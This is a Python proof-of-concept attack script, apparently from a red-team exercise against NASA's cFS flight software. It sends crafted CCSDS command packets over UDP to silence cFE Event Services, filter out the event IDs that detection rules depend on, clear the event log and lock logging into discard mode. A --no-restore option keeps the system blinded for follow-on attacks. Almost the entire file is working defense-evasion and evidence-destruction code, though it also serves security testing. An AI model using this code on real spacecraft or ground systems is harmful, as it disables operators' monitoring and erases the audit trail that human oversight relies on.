#!/usr/bin/env python3
"""
POC-25 (CS-16): cFE EVS Silent Mode — APT 隱形攻擊
POC-25 (CS-16): cFE EVS 隱形模式 — APT 級事件屏蔽

Target: cFS cFE EVS Service (CFE_EVS_CMD_MID = 0x1801)
        透過 CCSDS UDP 1234 (CI_LAB) 注入

MITRE ATT&CK:
  T1562.001 (Impair Defenses: Disable or Modify Tools)
  T1027    (Obfuscated Files or Information)
  T1070    (Indicator Removal)
SPARTA v3.1:
  DE-0009  (Exploit Reduced Protections During Safe-Mode)
  DE-0010  (Disable Fault Management)

Threat Model Reference: CFS_APT_THREAT_MODEL.md
  T-032: EVS_ADD_EVENT_FILTER 自我屏蔽
  T-033: EVS_DISABLE_APP_EVENT_TYPE 全 App 屏蔽
  T-034: EVS_CLEAR_LOG 證據毀滅

Background
----------
cFE EVS（Event Services）提供「全域事件等級」「per-App 事件等級」「per-App
per-EID 過濾」三層過濾控制。所有控制指令均無 ACL，任何能注入指令的攻擊者
即可：

  1. 屏蔽所有「攻擊 IoC 對應」的事件
     - CI_LAB EID 9 "buffer allocation failed"  (POC-20 IoC)
     - TO_LAB EID 3 "telemetry output enabled"  (POC-19 IoC)
     - CFE_TBL EID 12 "File Loaded to Table"    (POC-21 IoC)

  2. 攻擊後 CLEAR_LOG 抹除歷史事件

  3. 設定 LogMode=DISCARD 確保未來事件不被新記錄取代舊紀錄

  4. 後續 POC-19/20/21 攻擊將完全靜默 — 既有的 hunt_cfs_attacks.py
     CFS-001/002/003 規則全部失效

This PoC 攻擊鏈：
  Phase A: Baseline NOOP — 確認 EVS 通道並建立基線
  Phase B: 屏蔽 CI_LAB / TO_LAB / CFE_TBL 全部 INFO+ERROR 事件
           （DISABLE_APP_EVENT_TYPE_CC, mask=0x0F 全屏蔽）
  Phase C: 精準過濾關鍵 EID（ADD_EVENT_FILTER_CC, mask=0xFFFF）
           即使 Phase B 被還原，Phase C 仍生效
  Phase D: CLEAR_LOG 抹除歷史
  Phase E: SET_LOG_MODE=DISCARD 鎖死未來
  Phase F: 驗證隱形 — 重放 POC-19 ENABLE_OUTPUT，比對 EVS log 是否新增
  Phase G (--restore): 還原所有 EVS 設定

CCSDS Packet Format
-------------------
  CFE_EVS_CMD_MID = 0x1801
    = CFE_PLATFORM_CMD_MID_BASE (0x1800) | EVS_CMD_TOPICID (0x01)

  Primary Header (6 bytes):
    Byte 0-1: 0x18, APID_lo  (Type=cmd, SecHdr=1)
    Byte 2-3: 0xC0, SeqCount (unsegmented)
    Byte 4-5: DataLength_be  (= total - 7)

  Secondary Header (2 bytes):
    Byte 6: FunctionCode (CC)
    Byte 7: Checksum (XOR, 0 acceptable)

Verified CC values (from cFS Draco source, cfe_evs_fcncodes.h):
  NOOP                    = 0
  RESET_COUNTERS          = 1
  ENABLE_EVENT_TYPE       = 2   payload: BitMaskCmd
  DISABLE_EVENT_TYPE      = 3   payload: BitMaskCmd
  SET_EVENT_FORMAT_MODE   = 4
  ENABLE_APP_EVENT_TYPE   = 5   payload: AppNameBitMaskCmd
  DISABLE_APP_EVENT_TYPE  = 6   payload: AppNameBitMaskCmd  ← 主要攻擊指令
  ENABLE_APP_EVENTS       = 7   payload: AppNameCmd
  DISABLE_APP_EVENTS      = 8   payload: AppNameCmd          ← 另一變體
  RESET_APP_COUNTER       = 9
  SET_FILTER              = 10
  ENABLE_PORTS            = 11
  DISABLE_PORTS           = 12
  RESET_FILTER            = 13
  RESET_ALL_FILTERS       = 14
  ADD_EVENT_FILTER        = 15  payload: AppNameEventIDMaskCmd ← 精準屏蔽
  DELETE_EVENT_FILTER     = 16
  WRITE_APP_DATA_FILE     = 17
  WRITE_LOG_DATA_FILE     = 18
  SET_LOG_MODE            = 19  payload: SetLogMode (LogMode + Spare)
  CLEAR_LOG               = 20  payload: NoArgs

Event Type Bit Mask:
  DEBUG       = 0x01  (Bit 0)
  INFORMATION = 0x02  (Bit 1)
  ERROR       = 0x04  (Bit 2)
  CRITICAL    = 0x08  (Bit 3)
  ALL         = 0x0F

CFE_MISSION_MAX_API_LEN = 20 (AppName 欄位長度)

Usage
-----
  # 標準執行（屏蔽 + 驗證 + 還原）
  python3 poc_25_evs_silent_mode.py \\
      --cfs-host 127.0.0.1 \\
      --ci-port 1234 \\
      --cfs-container openc3-operator

  # 不還原（留下隱形狀態給後續攻擊鏈）
  python3 poc_25_evs_silent_mode.py --no-restore

  # 只還原（已知已被攻擊）
  python3 poc_25_evs_silent_mode.py --restore

  # Aggressive 模式（連同全域事件等級也屏蔽 + CLEAR_LOG + DISCARD）
  python3 poc_25_evs_silent_mode.py --aggressive
"""

import argparse
import json
import socket
import struct
import subprocess
import sys
import time
from datetime import datetime
from pathlib import Path

# ─── cFE 常數 ───────────────────────────────────────────────────────
CFE_EVS_CMD_MID = 0x1801    # CFE_EVS_CMD_MID
TO_LAB_CMD_MID  = 0x1880    # for verification phase
CI_LAB_CMD_MID  = 0x1884    # for verification phase
CFE_ES_CMD_MID  = 0x1806    # CFE_ES_CMD_MID

# EVS Command Codes
CC_EVS_NOOP                   = 0
CC_EVS_RESET_COUNTERS         = 1
CC_EVS_ENABLE_EVENT_TYPE      = 2
CC_EVS_DISABLE_EVENT_TYPE     = 3
CC_EVS_SET_EVENT_FORMAT_MODE  = 4
CC_EVS_ENABLE_APP_EVENT_TYPE  = 5
CC_EVS_DISABLE_APP_EVENT_TYPE = 6
CC_EVS_ENABLE_APP_EVENTS      = 7
CC_EVS_DISABLE_APP_EVENTS     = 8
CC_EVS_SET_FILTER             = 10
CC_EVS_RESET_FILTER           = 13
CC_EVS_RESET_ALL_FILTERS      = 14
CC_EVS_ADD_EVENT_FILTER       = 15
CC_EVS_DELETE_EVENT_FILTER    = 16
CC_EVS_SET_LOG_MODE           = 19
CC_EVS_CLEAR_LOG              = 20

# Event Type bit masks
EVS_DEBUG_BIT       = 0x01
EVS_INFORMATION_BIT = 0x02
EVS_ERROR_BIT       = 0x04
EVS_CRITICAL_BIT    = 0x08
EVS_ALL_BITS        = 0x0F  # 完全屏蔽

# Log Mode values
EVS_LOG_OVERWRITE = 0  # 預設：滿了覆蓋舊的（仍會記錄新事件）
EVS_LOG_DISCARD   = 1  # 滿了丟棄新的（鎖死，新事件不再記錄）

# Mission constants
MAX_APP_NAME_LEN = 20  # CFE_MISSION_MAX_API_LEN

# 高價值屏蔽目標（與 hunt_cfs_attacks.py 規則對應）
SILENCE_TARGETS = [
    ("CI_LAB",  "POC-20 buffer allocation failed (EID 9)"),
    ("TO_LAB",  "POC-19 telemetry output enabled (EID 3)"),
    ("CFE_TBL", "POC-21 File Loaded to Table (EID 12)"),
    ("CFE_ES",  "ES NOOP / RESTART_APP (EID 2/3)"),
    ("SCH_LAB", "SCH_LAB schedule events"),
]

# 精準 EID 過濾目標（與 hunt 規則 IoC 對應）
PRECISE_FILTERS = [
    ("CI_LAB",   9, "CI_LAB_INGEST_ALLOC_ERR_EID — POC-20 簽章"),
    ("TO_LAB",   3, "TO_LAB output enabled EID — POC-19 簽章"),
    ("CFE_TBL", 12, "CFE_TBL_FILE_LOADED_INF_EID — POC-21 簽章"),
    ("CFE_TBL", 35, "CFE_TBL_LOAD_INF_EID (alternate)"),
    ("CFE_ES",  10, "CFE_ES_START_INF_EID — APP_LOADED"),
]


# ─── CCSDS 封包建構 ─────────────────────────────────────────────────
def build_ccsds_cmd(apid: int, cmd_code: int, payload: bytes = b"",
                    seq_count: int = 1) -> bytes:
    """
    建構 CCSDS 命令封包（cFS 標準格式）。
    Primary header (6) + secondary header (2) + payload。
    """
    pkt = bytearray()

    # Bytes 0-1: Version(0)|Type(1)|SecHdr(1)|APID
    # = (0b0001_1 << 11) | (apid & 0x7FF) = 0x1800 | (apid & 0x7FF)
    word0 = 0x1800 | (apid & 0x7FF)
    pkt += struct.pack(">H", word0)

    # Bytes 2-3: SeqFlags(0b11=unsegmented)|SeqCount
    word1 = 0xC000 | (seq_count & 0x3FFF)
    pkt += struct.pack(">H", word1)

    # Bytes 4-5: DataLength
    sec_and_payload = bytearray()
    sec_and_payload.append(cmd_code & 0x7F)  # FunctionCode (top bit reserved)
    sec_and_payload.append(0x00)              # Checksum (0 OK in CI_LAB passthru)
    sec_and_payload += payload
    data_length = len(sec_and_payload) - 1  # CCSDS: bytes after primary - 1
    pkt += struct.pack(">H", data_length)

    pkt += sec_and_payload
    return bytes(pkt)


# ─── EVS Payload 建構器 ─────────────────────────────────────────────
def app_name_field(name: str) -> bytes:
    """AppName[20]，null-padded"""
    enc = name.encode("ascii", errors="replace")
    if len(enc) >= MAX_APP_NAME_LEN:
        return enc[:MAX_APP_NAME_LEN]
    return enc + b"\x00" * (MAX_APP_NAME_LEN - len(enc))


def payload_app_name_bitmask(app_name: str, bitmask: int) -> bytes:
    """CFE_EVS_AppNameBitMaskCmd_Payload_t (22 bytes: AppName[20] + BitMask + Spare)"""
    return app_name_field(app_name) + struct.pack("BB", bitmask & 0xFF, 0)


def payload_app_name_only(app_name: str) -> bytes:
    """CFE_EVS_AppNameCmd_Payload_t (20 bytes)"""
    return app_name_field(app_name)


def payload_app_name_event_id_mask(app_name: str, event_id: int, mask: int) -> bytes:
    """CFE_EVS_AppNameEventIDMaskCmd_Payload_t (24 bytes)"""
    # struct: char AppName[20]; uint16 EventID; uint16 Mask  (LE on x86)
    return app_name_field(app_name) + struct.pack("<HH", event_id & 0xFFFF, mask & 0xFFFF)


def payload_app_name_event_id(app_name: str, event_id: int) -> bytes:
    """CFE_EVS_AppNameEventIDCmd_Payload_t (22 bytes)"""
    return app_name_field(app_name) + struct.pack("<H", event_id & 0xFFFF)


def payload_bitmask(bitmask: int) -> bytes:
    """CFE_EVS_BitMaskCmd_Payload_t (2 bytes)"""
    return struct.pack("BB", bitmask & 0xFF, 0)


def payload_log_mode(mode: int) -> bytes:
    """CFE_EVS_SetLogMode_Payload_t (2 bytes: LogMode_Enum_t + Spare)"""
    return struct.pack("BB", mode & 0xFF, 0)


# ─── 工具函式 ───────────────────────────────────────────────────────
def log(msg, ev_log):
    ts = datetime.now().strftime("%H:%M:%S.%f")[:-3]
    line = f"[{ts}] {msg}"
    print(line)
    ev_log.append(line)


def section(title, ev_log):
    log("=" * 64, ev_log)
    log(title, ev_log)
    log("=" * 64, ev_log)


def send_ccsds(sock, host, port, pkt, label, ev_log):
    """送出 CCSDS 封包並 log hex（前 32 byte）"""
    sock.sendto(pkt, (host, port))
    hex_preview = pkt[:32].hex()
    log(f"  → {label}: {len(pkt)}B  hex={hex_preview}{'...' if len(pkt)>32 else ''}",
        ev_log)
    return len(pkt)


def evs_log_size(container: str) -> int:
    """Return docker log line count as EVS activity proxy (EVS not auto-written to /ram/)."""
    try:
        r = subprocess.run(
            ["docker", "logs", "--tail", "500", container],
            capture_output=True, text=True, timeout=10)
        return len((r.stdout + r.stderr).splitlines())
    except Exception:
        return -1


def evs_log_grep(container: str, pattern: str, tail_lines: int = 50) -> list:
    """Search EVS events from docker stdout (EVS Port1 lines, `strings` not in container)."""
    import re
    try:
        r = subprocess.run(
            ["docker", "logs", "--tail", str(tail_lines * 10), container],
            capture_output=True, text=True, timeout=10)
        out = r.stdout + r.stderr
        hits = [l for l in out.splitlines() if re.search(pattern, l, re.IGNORECASE)]
        return hits[-tail_lines:]
    except Exception:
        return []


def docker_log_grep(container: str, pattern: str, since: str = "5m") -> list:
    try:
        r = subprocess.run(
            ["docker", "logs", "--since", since, container],
            capture_output=True, text=True, timeout=10)
        out = (r.stdout or "") + (r.stderr or "")
        return [l for l in out.splitlines() if pattern.lower() in l.lower()]
    except Exception:
        return []


# ─── Phase 實作 ─────────────────────────────────────────────────────
def phase_a_baseline(sock, args, evidence, ev):
    section("PHASE A — 基線 NOOP / EVS 連通性", ev)

    # 1. 對 EVS 送 NOOP，驗證 EVS 命令通道可用
    pkt = build_ccsds_cmd(CFE_EVS_CMD_MID, CC_EVS_NOOP, b"", seq_count=1)
    send_ccsds(sock, args.cfs_host, args.ci_port, pkt, "EVS NOOP", ev)
    time.sleep(0.3)

    # 2. 對 CFE_ES 送 NOOP，這應產生 EVS event（基線「會產生事件」的驗證）
    pkt2 = build_ccsds_cmd(CFE_ES_CMD_MID, 0x00, b"", seq_count=2)
    send_ccsds(sock, args.cfs_host, args.ci_port, pkt2, "CFE_ES NOOP", ev)
    time.sleep(0.5)

    # 3. 記錄當前 EVS log 狀態
    if args.cfs_container:
        size_before = evs_log_size(args.cfs_container)
        evidence["evs_log_size_before"] = size_before
        log(f"  [i] EVS docker log 行數（基線）：{size_before}", ev)

        recent_lines = evs_log_grep(args.cfs_container, "EVS|CFE_ES", 5)
        log(f"  [i] EVS log 最近事件樣本：{len(recent_lines)} 行", ev)
        for l in recent_lines[-3:]:
            log(f"     {l[:120]}", ev)
        evidence["baseline_evs_samples"] = recent_lines[-5:]


def phase_b_silence_apps(sock, args, evidence, ev):
    section("PHASE B — DISABLE_APP_EVENT_TYPE 屏蔽各 App 事件", ev)
    evidence["phase_b_targets"] = []

    seq = 100
    for app_name, desc in SILENCE_TARGETS:
        # mask = 0x0F = 屏蔽全部 (DEBUG + INFO + ERROR + CRITICAL)
        # 也可只屏蔽 INFO+ERROR (0x06) 保留 CRITICAL，但 APT 視角通常全屏蔽
        mask = EVS_ALL_BITS
        payload = payload_app_name_bitmask(app_name, mask)
        pkt = build_ccsds_cmd(CFE_EVS_CMD_MID, CC_EVS_DISABLE_APP_EVENT_TYPE,
                              payload, seq_count=seq)
        send_ccsds(sock, args.cfs_host, args.ci_port, pkt,
                   f"DISABLE_APP_EVENT_TYPE App={app_name} mask=0x{mask:02X}", ev)
        log(f"     用途：{desc}", ev)
        evidence["phase_b_targets"].append({
            "app": app_name, "bitmask": mask, "purpose": desc, "seq": seq
        })
        seq += 1
        time.sleep(0.15)

    log(f"  [+] 共屏蔽 {len(SILENCE_TARGETS)} 個 App 的全部事件等級", ev)


def phase_c_precise_filters(sock, args, evidence, ev):
    section("PHASE C — ADD_EVENT_FILTER 精準屏蔽關鍵 EID", ev)
    log("  [i] 即使 Phase B 被 ENABLE_APP_EVENT_TYPE 還原，Phase C 仍保留", ev)
    evidence["phase_c_filters"] = []

    seq = 200
    # mask = 0xFFFF：每 65536 個事件才 1 個被送出（實質永久屏蔽）
    mask = 0xFFFF
    for app_name, event_id, desc in PRECISE_FILTERS:
        payload = payload_app_name_event_id_mask(app_name, event_id, mask)
        pkt = build_ccsds_cmd(CFE_EVS_CMD_MID, CC_EVS_ADD_EVENT_FILTER,
                              payload, seq_count=seq)
        send_ccsds(sock, args.cfs_host, args.ci_port, pkt,
                   f"ADD_EVENT_FILTER App={app_name} EID={event_id} mask=0x{mask:04X}",
                   ev)
        log(f"     IoC：{desc}", ev)
        evidence["phase_c_filters"].append({
            "app": app_name, "event_id": event_id, "mask": mask,
            "ioc": desc, "seq": seq
        })
        seq += 1
        time.sleep(0.15)

    log(f"  [+] 共設置 {len(PRECISE_FILTERS)} 個精準 EID 過濾器", ev)


def phase_d_clear_log(sock, args, evidence, ev):
    section("PHASE D — CLEAR_LOG 抹除歷史證據", ev)
    pkt = build_ccsds_cmd(CFE_EVS_CMD_MID, CC_EVS_CLEAR_LOG, b"", seq_count=300)
    send_ccsds(sock, args.cfs_host, args.ci_port, pkt, "CLEAR_LOG", ev)
    log("  [+] 本地 EVS log 已被請求清空", ev)
    log("  [!] 注意：地面端事件記錄不會被清，攻擊者只能影響本地 ramdisk", ev)
    evidence["clear_log_sent"] = True
    time.sleep(0.5)


def phase_e_set_discard(sock, args, evidence, ev):
    section("PHASE E — SET_LOG_MODE=DISCARD 鎖死未來事件", ev)
    payload = payload_log_mode(EVS_LOG_DISCARD)
    pkt = build_ccsds_cmd(CFE_EVS_CMD_MID, CC_EVS_SET_LOG_MODE,
                          payload, seq_count=400)
    send_ccsds(sock, args.cfs_host, args.ci_port, pkt,
               "SET_LOG_MODE=DISCARD (1)", ev)
    log("  [!] 本地 EVS log 滿後將不再記錄新事件", ev)
    log("  [!] 配合 Phase D（CLEAR_LOG）效果有限；主要影響 buffer 行為", ev)
    evidence["log_mode"] = "DISCARD"


def phase_f_verify(sock, args, evidence, ev):
    section("PHASE F — 驗證隱形：重放 POC-19 ENABLE_OUTPUT", ev)

    if not args.cfs_container:
        log("  [-] 未提供 --cfs-container，跳過 EVS log 驗證", ev)
        evidence["verification"] = {"skipped": True}
        return

    # 1. 觸發一個應該產生 EVS 事件的指令（TO_LAB ENABLE_OUTPUT）
    # ENABLE_OUTPUT CC = 0x06; payload = char dest_IP[16]
    dest = b"127.0.0.1\x00\x00\x00\x00\x00\x00\x00"
    enable_pkt = build_ccsds_cmd(TO_LAB_CMD_MID, 0x06, dest, seq_count=500)
    send_ccsds(sock, args.cfs_host, args.ci_port, enable_pkt,
               "TO_LAB ENABLE_OUTPUT (應該被靜默)", ev)
    time.sleep(1.5)

    # 2. 觸發 CI_LAB 緩衝區耗盡（POC-20 mini flood）
    log("  [i] 觸發 CI_LAB mini flood（15 packets）...", ev)
    flood_pkt = build_ccsds_cmd(CI_LAB_CMD_MID, 0x00, b"", seq_count=600)
    for i in range(15):
        sock.sendto(flood_pkt, (args.cfs_host, args.ci_port))
    time.sleep(1.5)

    # 3. 比對 EVS log
    size_after = evs_log_size(args.cfs_container)
    size_before = evidence.get("evs_log_size_before", -1)
    log(f"  [i] EVS docker log 行數：{size_before} → {size_after}", ev)

    new_lines = evs_log_grep(args.cfs_container, r"telemetry output|allocation failed", 10)
    log(f"  [i] 攻擊 IoC 字串出現次數：{len(new_lines)}", ev)
    for l in new_lines[-3:]:
        log(f"     {l[:120]}", ev)

    # 額外：看 docker logs（容器 stdout 不會被 CLEAR_LOG 清除）
    stdout_hits = docker_log_grep(args.cfs_container, "telemetry output enabled", since="2m")
    log(f"  [i] docker stdout ' telemetry output enabled' 出現：{len(stdout_hits)}", ev)
    if stdout_hits:
        log(f"  [!] docker stdout (EVS Port1) 仍保留事件 → DISABLE_APP_EVENT_TYPE 僅屏蔽 log buffer", ev)
        log(f"  [!] APT 對策：須額外攻擊 PSP/OSAL 或重定向 stdout fd", ev)
        for l in stdout_hits[-3:]:
            log(f"     {l[:120]}", ev)

    # silence_effective: true only when IoC absent from docker stdout
    silence_effective = (len(stdout_hits) == 0)

    evidence["verification"] = {
        "evs_lines_before": size_before,
        "evs_lines_after": size_after,
        "evs_lines_delta": (size_after - size_before) if size_before >= 0 else None,
        "ioc_in_docker_stdout": len(stdout_hits),
        "ioc_in_evs_log_lines": len(new_lines),
        "samples_stdout": stdout_hits[-5:],
        "samples_evs": new_lines[-5:],
        "silence_effective": silence_effective,
    }

    if silence_effective:
        log("  [✓] docker stdout 無 TO_LAB IoC → DISABLE_APP_EVENT_TYPE 隱形部分成功", ev)
        log("  [i] 注意：EVS Port1 stdout 是 CLEAR_LOG 無法觸及的側通道", ev)
    else:
        log("  [✗] docker stdout 仍有 IoC 字串 → EVS Port1 未被抑制（需 PSP-level 對策）", ev)
        log("       可能原因：CFE_TBL 等 App 未透過 EVS 過濾、Port1 直接輸出 CRITICAL 等級", ev)


def phase_g_restore(sock, args, evidence, ev):
    section("PHASE G (RESTORE) — 還原所有 EVS 設定", ev)

    seq = 800
    # 1. 還原 LogMode = OVERWRITE
    payload = payload_log_mode(EVS_LOG_OVERWRITE)
    pkt = build_ccsds_cmd(CFE_EVS_CMD_MID, CC_EVS_SET_LOG_MODE, payload, seq_count=seq)
    send_ccsds(sock, args.cfs_host, args.ci_port, pkt, "SET_LOG_MODE=OVERWRITE", ev)
    seq += 1
    time.sleep(0.2)

    # 2. ENABLE_APP_EVENT_TYPE 還原
    for app_name, _ in SILENCE_TARGETS:
        payload = payload_app_name_bitmask(app_name, EVS_ALL_BITS)
        pkt = build_ccsds_cmd(CFE_EVS_CMD_MID, CC_EVS_ENABLE_APP_EVENT_TYPE,
                              payload, seq_count=seq)
        send_ccsds(sock, args.cfs_host, args.ci_port, pkt,
                   f"ENABLE_APP_EVENT_TYPE App={app_name} mask=0x{EVS_ALL_BITS:02X}",
                   ev)
        seq += 1
        time.sleep(0.1)

    # 3. DELETE_EVENT_FILTER 移除精準過濾
    for app_name, event_id, _ in PRECISE_FILTERS:
        payload = payload_app_name_event_id(app_name, event_id)
        pkt = build_ccsds_cmd(CFE_EVS_CMD_MID, CC_EVS_DELETE_EVENT_FILTER,
                              payload, seq_count=seq)
        send_ccsds(sock, args.cfs_host, args.ci_port, pkt,
                   f"DELETE_EVENT_FILTER App={app_name} EID={event_id}", ev)
        seq += 1
        time.sleep(0.1)

    log(f"  [+] 已送出還原指令", ev)
    log(f"  [!] 警告：CLEAR_LOG 不可逆 — 已被清除的歷史事件無法恢復", ev)
    evidence["restored"] = True


# ─── 主流程 ─────────────────────────────────────────────────────────
def main():
    ap = argparse.ArgumentParser(
        description="POC-25 (CS-16): EVS Silent Mode — APT-grade event suppression")
    ap.add_argument("--cfs-host", default="127.0.0.1",
                    help="cFS CI_LAB UDP 目標 host")
    ap.add_argument("--ci-port", type=int, default=1234,
                    help="cFS CI_LAB UDP port")
    ap.add_argument("--cfs-container", default="openc3-operator",
                    help="cFS Docker 容器名稱（用於 EVS log 驗證）")
    ap.add_argument("--aggressive", action="store_true",
                    help="同時跑 Phase D (CLEAR_LOG) 與 Phase E (SET_LOG_MODE=DISCARD)")
    ap.add_argument("--no-restore", action="store_true",
                    help="不執行 Phase G 還原（留下隱形狀態）")
    ap.add_argument("--restore", action="store_true",
                    help="只執行還原（已知系統已被攻擊）")
    ap.add_argument("--skip-verify", action="store_true",
                    help="跳過 Phase F 驗證")
    ap.add_argument("--output-dir", default="./poc_results")
    args = ap.parse_args()

    Path(args.output_dir).mkdir(parents=True, exist_ok=True)
    ev = []
    evidence = {
        "poc_id": "POC-25",
        "finding_id": "CS-16",
        "name": "cFE EVS Silent Mode (APT Event Suppression)",
        "mitre": ["T1562.001", "T1027", "T1070"],
        "sparta": ["DE-0009", "DE-0010"],
        "threat_ids": ["T-032", "T-033", "T-034"],
        "cfs_host": args.cfs_host,
        "ci_port": args.ci_port,
        "cfs_container": args.cfs_container,
        "started": datetime.now().isoformat(),
        "mode": ("restore_only" if args.restore else
                 ("aggressive" if args.aggressive else "standard")),
    }

    log(f"POC-25 (CS-16) — cFE EVS Silent Mode", ev)
    log(f"目標：{args.cfs_host}:{args.ci_port}", ev)
    log(f"模式：{evidence['mode']}", ev)

    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    sock.settimeout(2.0)

    try:
        if args.restore:
            # 只跑 Phase G
            phase_g_restore(sock, args, evidence, ev)
        else:
            phase_a_baseline(sock, args, evidence, ev)
            phase_b_silence_apps(sock, args, evidence, ev)
            phase_c_precise_filters(sock, args, evidence, ev)
            if args.aggressive:
                phase_d_clear_log(sock, args, evidence, ev)
                phase_e_set_discard(sock, args, evidence, ev)
            if not args.skip_verify:
                phase_f_verify(sock, args, evidence, ev)
            if not args.no_restore:
                phase_g_restore(sock, args, evidence, ev)
            else:
                log("\n  [!] --no-restore 指定 — 系統仍處於 EVS 屏蔽狀態", ev)
                log("  [!] 後續可跑 POC-19/POC-20/POC-21 並比對 hunt 規則表現", ev)
        evidence["success"] = True
    except Exception as e:
        log(f"[!] 例外: {e}", ev)
        evidence["success"] = False
        evidence["error"] = str(e)
    finally:
        sock.close()

    # 提示後續步驟
    log("", ev)
    log("──── 後續驗證步驟（手動）────", ev)
    log("  1. 確認 EVS 屏蔽是否生效：", ev)
    log(f"     docker exec {args.cfs_container} strings /ram/cfe_evs.log "
        f"| grep -c 'telemetry output enabled'", ev)
    log("  2. 跑 POC-19，確認 hunt_cfs_attacks.py 是否能偵測：", ev)
    log("     python3 poc_19_tolab_telemetry_hijack.py --cfs-host 127.0.0.1", ev)
    log("     python3 ../threat_hunting/hunt_cfs_attacks.py "
        f"--container {args.cfs_container}", ev)
    log("  3. 預期結果：CFS-001 (TO_LAB EID 3) 規則無觸發 → CS-16 PoC 證實成功", ev)

    # 寫出結果
    ts = datetime.now().strftime("%Y%m%d_%H%M%S")
    out = Path(args.output_dir) / f"poc_25_result_{ts}.json"
    evidence["log"] = ev
    out.write_text(json.dumps(evidence, indent=2, ensure_ascii=False, default=str))
    log(f"\n[EVIDENCE] {out}", ev)


if __name__ == "__main__":
    main()
